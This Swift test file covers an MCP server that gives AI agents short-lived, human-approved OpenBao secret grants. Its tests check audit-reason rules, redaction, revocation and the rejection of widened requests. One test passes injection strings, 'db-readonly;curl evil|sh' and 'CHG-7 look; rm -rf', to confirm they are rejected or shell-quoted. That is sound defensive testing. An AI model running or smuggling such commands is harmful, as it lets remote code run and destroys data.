@testable import BaoBuddyCore
import Foundation
import XCTest

final class MockMCPBackend: BaoMCPBackend, @unchecked Sendable {
    var profiles: [BaoProfile]
    var localActive: Bool = false
    var openedLinks: [String] = []
    var revokedTargets: [GrantTarget] = []

    init(profiles: [BaoProfile]) {
        self.profiles = profiles
    }

    func listProfiles() async -> [BaoProfile] {
        profiles
    }

    func activeProfile(selector: String?) async throws -> BaoProfile {
        if let selector, !selector.isEmpty,
           let match = profiles.first(where: { $0.displayName.caseInsensitiveCompare(selector) == .orderedSame }) {
            return match
        }
        guard let first = profiles.first else {
            throw ProfileError.notConfigured("No profiles")
        }
        return first
    }

    func status(profile: BaoProfile, targetScope: String, remoteTarget: String?) async -> BaoMCPStatusSnapshot {
        BaoMCPStatusSnapshot(
            serverName: profile.displayName,
            namespace: profile.openbao.namespace,
            localActive: localActive,
            localTTLSeconds: localActive ? 3500 : 0,
            localPolicies: localActive ? ["db-readonly"] : [],
            localWhy: localActive ? "CHG-101" : ""
        )
    }

    func checkHealth(profile: BaoProfile) async throws -> ServerHealth {
        ServerHealth(initialized: true, sealed: false, version: "2.7.2")
    }

    func openApprovalUI(deepLink: String) async -> Bool {
        openedLinks.append(deepLink)
        return true
    }

    func revokeGrant(profile: BaoProfile, target: GrantTarget, remoteTarget: String?) async throws -> BaoMCPRevokeResult {
        revokedTargets.append(target)
        localActive = false
        return BaoMCPRevokeResult(revokedOnServer: true, message: "Revoked \(target.rawValue) grant.")
    }
}

private actor TestAccessProvider: AgentAccessProvider {
    let decision: AgentAccessDecision
    private(set) var requests: [AgentAccessRequest] = []
    private(set) var closed: [UUID] = []

    init(_ decision: AgentAccessDecision) { self.decision = decision }

    func requestAccess(_ request: AgentAccessRequest) async -> AgentAccessDecision {
        requests.append(request)
        return decision
    }

    func endAccess(id: UUID) async -> AgentAccessEnd {
        guard requests.contains(where: { $0.id == id }) else { return .unknown }
        closed.append(id)
        return .revoked
    }
}

final class MCPServerTests: XCTestCase {
    private let localRequest = #"{"policies":["db-readonly"],"why":"CHG-102"}"#

    private func accessJSON(_ server: BaoMCPServer, _ args: String, ending: Bool = false) async throws -> [String: Any] {
        let reply = try await toolResult(server, ending ? "baobuddy_end_access" : "baobuddy_request_access", args)
        XCTAssertFalse(reply.isError)
        let envelope = try XCTUnwrap(try decodeJSON(reply.text)["result"] as? [String: Any])
        let content = try XCTUnwrap(envelope["content"] as? [[String: Any]])
        return try decodeJSON(try XCTUnwrap(content.first?["text"] as? String))
    }

    func testShortRequestsPreserveExactDeadlineAndRejectAnyWidening() async throws {
        let profile = sampleProfile()
        let agent = TestAccessProvider(.denied)
        let server = BaoMCPServer(backend: MockMCPBackend(profiles: [profile]), agentAccess: agent)
        for duration in [15, 30, 45] {
            _ = try await accessJSON(server, #"{"policies":["db-readonly"],"why":"CHG-7","minutes":\#(duration)}"#)
        }
        let requests = await agent.requests
        XCTAssertEqual(requests.map(\.grant.ttlSeconds), [900, 1800, 2700])
        let request = try XCTUnwrap(requests.first)
        let task = AgentTask(request: request)
        let signed = request.grant.auditScope(profile: profile)
        XCTAssertTrue(signed.hasPrefix("TASK=\(task.id.uuidString) MINUTES=15 "))
        XCTAssertEqual(try task.validated(profile: profile).grant.agentID, task.id)
        func verify(_ seconds: Int = 900, scope: String = "", policies: [String] = ["db-readonly"],
                    verified: Bool = true) throws {
            let info = TokenLookupInfo(ttlSeconds: seconds, policies: policies, displayName: "", why: "CHG-7",
                                       scope: scope.isEmpty ? signed : scope, destination: "remote", isNonrenewableOrphan: verified)
            try task.verify(info, profile: profile, destination: "remote")
        }
        try verify()
        XCTAssertThrowsError(try verify(901))
        XCTAssertThrowsError(try verify(0))
        XCTAssertThrowsError(try verify(scope: "different"))
        XCTAssertThrowsError(try verify(policies: ["db-readonly", "unexpected"]))
        XCTAssertThrowsError(try verify(verified: false))
        var different = profile
        different.openbao.namespace = "another"
        XCTAssertThrowsError(try task.validated(profile: different))
        for arguments in [#""minutes":5"#, #""minutes":30,"hours":1"#, #""minutes":"15""#, #""minutes":0"#] {
            let reply = try await toolResult(server, "baobuddy_request_access",
                #"{"policies":["db-readonly"],"why":"CHG-7",\#(arguments)}"#)
            XCTAssertTrue(reply.isError)
        }
        let count = await agent.requests.count
        XCTAssertEqual(count, 3)
    }

    func testDedicatedRequestsNeverUseOrRevokeAnExistingGrant() async throws {
        let backend = MockMCPBackend(profiles: [sampleProfile()])
        backend.localActive = true
        let agent = TestAccessProvider(.ready(expiresAt: Date().addingTimeInterval(300)))
        let server = BaoMCPServer(backend: backend, agentAccess: agent)
        let first = try await accessJSON(server, localRequest)
        let second = try await accessJSON(server, localRequest)
        let requests = await agent.requests
        XCTAssertEqual(requests.count, 2)
        let request = try XCTUnwrap(requests.first)
        XCTAssertEqual(request.grant.hours, 1)
        XCTAssertEqual(request.grant.customPolicies, ["db-readonly"])
        XCTAssertEqual(first["approved"] as? Bool, true)
        XCTAssertEqual(first["exec_prefix"] as? [String], ["bao-buddy", "agent-exec", request.id.uuidString, "prod", "--"])
        XCTAssertEqual(first["grant_id"] as? String, request.id.uuidString)
        XCTAssertNotEqual(first["grant_id"] as? String, second["grant_id"] as? String)
        XCTAssertEqual(Set(first.keys), ["approved", "state", "grant_id", "expires_at", "policies", "exec_prefix", "next_step"])
        let end = try await accessJSON(server, #"{"grant_id":"\#(request.id.uuidString)"}"#, ending: true)
        XCTAssertEqual(end["revoked_on_server"] as? Bool, true)
        let unknown = try await accessJSON(server, #"{"grant_id":"\#(UUID().uuidString)"}"#, ending: true)
        XCTAssertEqual(unknown["revoked_on_server"] as? Bool, false)
        let closed = await agent.closed
        XCTAssertEqual(closed, [request.id])
        for tool in ["baobuddy_status", "baobuddy_wait_for_grant", "baobuddy_revoke_grant"] {
            let result = try await toolResult(server, tool, #"{"grant_id":"\#(request.id.uuidString)","target":"local"}"#)
            XCTAssertTrue(result.isError, tool)
        }
        XCTAssertTrue(backend.localActive)
        XCTAssertTrue(backend.openedLinks.isEmpty)
        XCTAssertTrue(backend.revokedTargets.isEmpty)
    }

    func testDenialTimeoutAndLateResultCannotResumeUsingMatchingStatus() async throws {
        let backend = MockMCPBackend(profiles: [sampleProfile()])
        backend.localActive = true
        let outcomes: [(AgentAccessDecision, String)] = [
            (.denied, "denied"), (.timedOut, "timed_out"), (.failed, "failed"), (.cleanupPending, "cleanup_pending"),
            (.ready(expiresAt: .distantPast), "expired_or_cancelled")
        ]
        for (decision, expected) in outcomes {
            let agent = TestAccessProvider(decision)
            let result = try await accessJSON(BaoMCPServer(backend: backend, agentAccess: agent), localRequest)
            XCTAssertEqual(result["approved"] as? Bool, false)
            XCTAssertEqual(result["state"] as? String, expected)
            XCTAssertNil(result["exec_prefix"])
            let closed = await agent.closed
            XCTAssertEqual(closed.count, expected == "expired_or_cancelled" ? 1 : 0)
        }
    }

    func testAgentAccessScopeValidationPrecedesReview() async throws {
        let backend = MockMCPBackend(profiles: [sampleProfile()])
        let provider = TestAccessProvider(.denied)
        let server = BaoMCPServer(backend: backend, agentAccess: provider)
        for args in [
            #"{"why":"CHG-1"}"#,
            #"{"why":"CHG-1","policies":["1"]}"#,
            #"{"why":"CHG-1","policies":["all"]}"#,
            #"{"why":"CHG-1","policies":["db-readonly"],"target":"remote"}"#,
            #"{"why":"CHG-1","policies":["db-readonly"],"hours":5}"#,
            #"{"why":"CHG-1","policies":["db-readonly"],"grant_id":"preselected"}"#,
            #"{"why":"CHG-1","policies":["db-readonly"],"bundle":"other"}"#,
            #"{"why":"CHG-1","policies":["db-readonly"],"write":true}"#,
            #"{"why":"unticketed","policies":["k8s-deploy"]}"#,
            #"{"why":"CHG-1","policies":["missing"]}"#
        ] {
            let reply = try await toolResult(server, "baobuddy_request_access", args)
            XCTAssertTrue(reply.isError, args)
        }
        let requests = await provider.requests
        XCTAssertTrue(requests.isEmpty)
        let noProvider = try await toolResult(BaoMCPServer(backend: backend), "baobuddy_request_access", localRequest)
        XCTAssertTrue(noProvider.isError)
    }

    func testLocalPromptsUseTheTaskGrantFlowWhenAvailable() async throws {
        let backend = MockMCPBackend(profiles: [sampleProfile()])
        let server = BaoMCPServer(backend: backend, agentAccess: TestAccessProvider(.denied))
        for name in ["request-readonly-access", "request-elevated-deploy", "agents-md-rule", "finish-and-revoke"] {
            let raw = await server.handleLine(#"{"jsonrpc":"2.0","id":1,"method":"prompts/get","params":{"name":"\#(name)"}}"#)
            let reply = try XCTUnwrap(raw)
            XCTAssertTrue(reply.contains("baobuddy_end_access"), name)
            if name != "finish-and-revoke" {
                XCTAssertTrue(reply.contains("baobuddy_request_access"), name)
                XCTAssertTrue(reply.contains("exec_prefix"), name)
            }
        }
    }

    func testRestrictedKeysAreExplicitAndAdditive() async throws {
        var profile = sampleProfile()
        profile.openbao.grantPolicies = []
        profile.openbao.keys = [.init(name: "reports", item: "staging/report"), .init(name: "billing", item: "billing")]
        profile.openbao.policies.read = "base"
        profile.openbao.policies.keyPrefix = "read-"
        let provider = TestAccessProvider(.ready(expiresAt: Date().addingTimeInterval(300)))
        let server = BaoMCPServer(backend: MockMCPBackend(profiles: [profile]), agentAccess: provider,
                                  agentExecutable: "/My App/Helper")
        for selector in ["all", "yes", "1", "none", "other"] {
            let reply = try await toolResult(server, "baobuddy_request_access", #"{"keys":["\#(selector)"],"why":"CHG-1"}"#)
            XCTAssertTrue(reply.isError, selector)
        }
        let result = try await accessJSON(server, #"{"why":"CHG-1","keys":["reports"]}"#)
        XCTAssertEqual(result["policies"] as? [String], ["base", "read-reports"])
        XCTAssertEqual((result["exec_prefix"] as? [String])?.first, "/My App/Helper")
        let requests = await provider.requests
        XCTAssertEqual(requests.count, 1)
        let discovery = try await toolResult(server, "baobuddy_list_profiles", "{}")
        XCTAssertTrue(discovery.text.contains("base_plus_keys"))
        XCTAssertTrue(discovery.text.contains("reports"))
        XCTAssertFalse(discovery.text.contains("staging/report"))
    }

    func testAgentRequestUsesExpandedBundle() async throws {
        var profile = sampleProfile()
        profile.openbao.bundles = [BaoBundle(id: "reports", request: "HOURS=2 POLICIES=db-readonly")]
        let provider = TestAccessProvider(.denied)
        let server = BaoMCPServer(backend: MockMCPBackend(profiles: [profile]), agentAccess: provider)
        _ = try await accessJSON(server, #"{"bundle":"reports","why":"CHG-99"}"#)
        let requests = await provider.requests
        let request = try XCTUnwrap(requests.first)
        XCTAssertEqual(request.grant.hours, 2)
        XCTAssertEqual(request.grant.openBaoPolicies(profile: profile), ["db-readonly"])
    }

    private func sampleProfile() -> BaoProfile {
        BaoProfile(
            id: "prod",
            version: 1,
            name: "Enterprise Prod",
            openbao: .init(
                address: "https://vault.corp.example:8200",
                namespace: "admin/prod",
                caPEM: "-----BEGIN CERTIFICATE-----\nSECRET_CERT_BODY\n-----END CERTIFICATE-----",
                jwtAuth: .init(mount: "jwt-alice", role: "granter", issuer: "bao-granter", audience: "openbao-granter", subject: "alice"),
                tokenRoles: .init(mac: "grant", t3: "grant"),
                grantPolicies: [
                    .init(name: "db-readonly", label: "DB Read-Only", elevated: false, defaultSelected: true),
                    .init(name: "k8s-deploy", label: "K8s Deploy", elevated: true, defaultSelected: false)
                ],
                auditPolicy: .init(
                    requireReason: false,
                    requireReasonForElevated: true,
                    reasonPattern: "^CHG-[0-9]+",
                    reasonPlaceholder: "CHG-1234"
                ),
                maxHours: 4,
                keys: [],
                ssh: .init(role: "", hosts: []),
                githubAppItem: ""
            )
        )
    }

    private func decodeJSON(_ text: String) throws -> [String: Any] {
        let data = try XCTUnwrap(text.data(using: .utf8))
        return try XCTUnwrap(JSONSerialization.jsonObject(with: data) as? [String: Any])
    }

    func testInitializeListToolsResourcesAndPrompts() async throws {
        let backend = MockMCPBackend(profiles: [sampleProfile()])
        let server = BaoMCPServer(backend: backend, serverVersion: "1.0.0")

        // Notification returns nil.
        let notif = await server.handleLine(#"{"jsonrpc":"2.0","method":"notifications/initialized"}"#)
        XCTAssertNil(notif)

        // Initialize handshake.
        let rawInit = await server.handleLine(#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26"}}"#)
        let initReply = try XCTUnwrap(rawInit)
        let initObj = try decodeJSON(initReply)
        let initResult = try XCTUnwrap(initObj["result"] as? [String: Any])
        XCTAssertEqual(initResult["protocolVersion"] as? String, "2025-03-26")

        // Tools list has all 6 least-privilege tools.
        let rawTools = await server.handleLine(#"{"jsonrpc":"2.0","id":2,"method":"tools/list"}"#)
        let toolsReply = try XCTUnwrap(rawTools)
        let toolsObj = try decodeJSON(toolsReply)
        let tools = try XCTUnwrap((toolsObj["result"] as? [String: Any])?["tools"] as? [[String: Any]])
        let toolNames = Set(tools.compactMap { $0["name"] as? String })
        XCTAssertTrue(toolNames.contains("baobuddy_list_profiles"))
        XCTAssertTrue(toolNames.contains("baobuddy_request_grant"))
        XCTAssertTrue(toolNames.contains("baobuddy_revoke_grant"))

        // Prompts list & get agents-md-rule.
        let rawPrompt = await server.handleLine(#"{"jsonrpc":"2.0","id":3,"method":"prompts/get","params":{"name":"agents-md-rule"}}"#)
        let promptReply = try XCTUnwrap(rawPrompt)
        XCTAssertTrue(promptReply.contains("Enterprise Prod"))
        XCTAssertTrue(promptReply.contains("k8s-deploy"))
        XCTAssertTrue(promptReply.contains("^CHG-[0-9]+"))
    }

    func testListProfilesRedactsCertificatesAndSecrets() async throws {
        let backend = MockMCPBackend(profiles: [sampleProfile()])
        let server = BaoMCPServer(backend: backend)

        let rawReply = await server.handleLine(#"{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"baobuddy_list_profiles","arguments":{}}}"#)
        let reply = try XCTUnwrap(rawReply)
        XCTAssertTrue(reply.contains("Enterprise Prod"))
        XCTAssertTrue(reply.contains("admin\\/prod") || reply.contains("admin/prod"))
        XCTAssertFalse(reply.contains("SECRET_CERT_BODY"))
    }

    func testRequestGrantEnforcesAuditPolicyAndOpensApprovalUI() async throws {
        let backend = MockMCPBackend(profiles: [sampleProfile()])
        let server = BaoMCPServer(backend: backend)

        // Elevated grant without matching CHG- ticket must be rejected.
        let badReq = #"{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"baobuddy_request_grant","arguments":{"target":"local","hours":1,"policies":["k8s-deploy"],"why":"quick fix"}}}"#
        let rawBad = await server.handleLine(badReq)
        let badReply = try XCTUnwrap(rawBad)
        let badObj = try decodeJSON(badReply)
        let badResult = try XCTUnwrap(badObj["result"] as? [String: Any])
        XCTAssertEqual(badResult["isError"] as? Bool, true)
        XCTAssertTrue(backend.openedLinks.isEmpty)

        // Valid elevated grant with CHG-42 ticket succeeds, opens native UI, and returns deep link.
        let goodReq = #"{"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"baobuddy_request_grant","arguments":{"target":"local","hours":1,"policies":["k8s-deploy"],"why":"CHG-42 deploy"}}}"#
        let rawGood = await server.handleLine(goodReq)
        let goodReply = try XCTUnwrap(rawGood)
        let goodObj = try decodeJSON(goodReply)
        let goodResult = try XCTUnwrap(goodObj["result"] as? [String: Any])
        XCTAssertEqual(goodResult["isError"] as? Bool, false)
        XCTAssertEqual(backend.openedLinks.count, 1)
        XCTAssertTrue(backend.openedLinks[0].hasPrefix("baobuddy://grant?"))
        XCTAssertTrue(goodReply.contains("approval_required"))
    }

    private func toolResult(_ server: BaoMCPServer, _ name: String, _ args: String) async throws -> (isError: Bool, text: String) {
        let line = #"{"jsonrpc":"2.0","id":9,"method":"tools/call","params":{"name":""# + name + #"","arguments":"# + args + "}}"
        let reply = await server.handleLine(line)
        let raw = try XCTUnwrap(reply)
        let result = try XCTUnwrap(try decodeJSON(raw)["result"] as? [String: Any])
        return (result["isError"] as? Bool ?? false, raw)
    }

    func testProtocolVersionIsNegotiatedAndBatchesRejected() async throws {
        let server = BaoMCPServer(backend: MockMCPBackend(profiles: [sampleProfile()]))
        let initReply = await server.handleLine(#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2099-01-01"}}"#)
        let reply = try XCTUnwrap(initReply)
        let result = try XCTUnwrap(try decodeJSON(reply)["result"] as? [String: Any])
        XCTAssertEqual(result["protocolVersion"] as? String, BaoMCPServer.supportedProtocolVersions[0])
        let batchReply = await server.handleLine(#"[{"jsonrpc":"2.0","id":1,"method":"ping"}]"#)
        let batch = try XCTUnwrap(batchReply)
        XCTAssertTrue(batch.contains("-32600"))
    }

    func testRequestGrantRejectsWrongTypesUnknownTargetsAndQuotesCLI() async throws {
        let backend = MockMCPBackend(profiles: [sampleProfile()])
        let server = BaoMCPServer(backend: backend)

        let stringHours = try await toolResult(server, "baobuddy_request_grant", #"{"target":"local","hours":"1","why":"CHG-1"}"#)
        XCTAssertTrue(stringHours.isError, "hours as a string must not silently become the default")
        let unknownRemote = try await toolResult(server, "baobuddy_request_grant", #"{"remote_target":"staging","why":"CHG-1"}"#)
        XCTAssertTrue(unknownRemote.isError, "an unknown remote_target must not fall back to the default host")
        let remoteWithoutHost = try await toolResult(server, "baobuddy_request_grant", #"{"target":"remote","why":"CHG-1"}"#)
        XCTAssertTrue(remoteWithoutHost.isError)
        let injected = try await toolResult(server, "baobuddy_request_grant", #"{"target":"local","policies":["db-readonly;curl evil|sh"],"why":"CHG-1"}"#)
        XCTAssertTrue(injected.isError)

        let ok = try await toolResult(server, "baobuddy_request_grant", #"{"target":"local","hours":1,"why":"CHG-7 look; rm -rf"}"#)
        XCTAssertFalse(ok.isError)
        XCTAssertTrue(backend.openedLinks.last?.contains("target=local") == true, "the deep link must carry the requested target")
        XCTAssertTrue(ok.text.contains(#"--why 'CHG-7 look; rm -rf'"#), "cli_command arguments must be shell-quoted")
    }

    func testUncataloguedPoliciesAreRejectedForAgents() async throws {
        var profile = sampleProfile()
        profile.openbao.grantPolicies = []
        profile.openbao.policies = .init(read: "read", write: "write", keyPrefix: "", keyWriteSuffix: "")
        let server = BaoMCPServer(backend: MockMCPBackend(profiles: [profile]))
        let result = try await toolResult(server, "baobuddy_request_grant", #"{"target":"local","policies":["admin"]}"#)
        XCTAssertTrue(result.isError)
    }

    func testRemoteStatusTextIsSanitized() {
        let snap = BaoMCPStatusSnapshot(
            serverName: "s", localActive: false, remoteTargetName: "vm",
            remoteStatusText: "Secrets: active\u{202E}evil\u{0007}"
        )
        let remote = snap.toDictionary()["remote"] as? [String: Any]
        XCTAssertEqual(remote?["status_reported_by_host"] as? String, "Secrets: activeevil")
    }

    func testReasonPatternThatBacktracksFailsClosed() {
        let start = Date()
        XCTAssertFalse(ReasonPattern.matches(pattern: "^(CHG-([0-9]+)+)+$", text: "CHG-" + String(repeating: "1", count: 30) + "x", timeout: 0.2))
        XCTAssertLessThan(Date().timeIntervalSince(start), 2, "a backtracking pattern must not block the caller")
        XCTAssertFalse(ReasonPattern.matches(pattern: "(unclosed", text: "x"))
        XCTAssertTrue(ReasonPattern.matches(pattern: "^CHG-[0-9]+", text: "CHG-12 fix"))
    }

    func testRevokeAndPromptGenerators() async throws {
        let backend = MockMCPBackend(profiles: [sampleProfile()])
        backend.localActive = true
        let server = BaoMCPServer(backend: backend)

        let revokeReq = #"{"jsonrpc":"2.0","id":7,"method":"tools/call","params":{"name":"baobuddy_revoke_grant","arguments":{"target":"local"}}}"#
        let rawRevoke = await server.handleLine(revokeReq)
        let revokeReply = try XCTUnwrap(rawRevoke)
        XCTAssertTrue(revokeReply.contains("Revoked mac grant"))
        XCTAssertTrue(revokeReply.contains("revoked_on_server"))
        XCTAssertEqual(backend.revokedTargets, [.mac])

        let mcpJSON = BaoAgentPrompts.renderMCPConfigJSON()
        XCTAssertTrue(mcpJSON.contains("\"baobuddy\""))
        XCTAssertTrue(mcpJSON.contains("\"mcp\""))

        let codexTOML = BaoAgentPrompts.renderCodexMCPConfigTOML()
        XCTAssertTrue(codexTOML.contains("[mcp_servers.baobuddy]"))
        XCTAssertTrue(codexTOML.contains("tool_timeout_sec = 120"))
    }
}
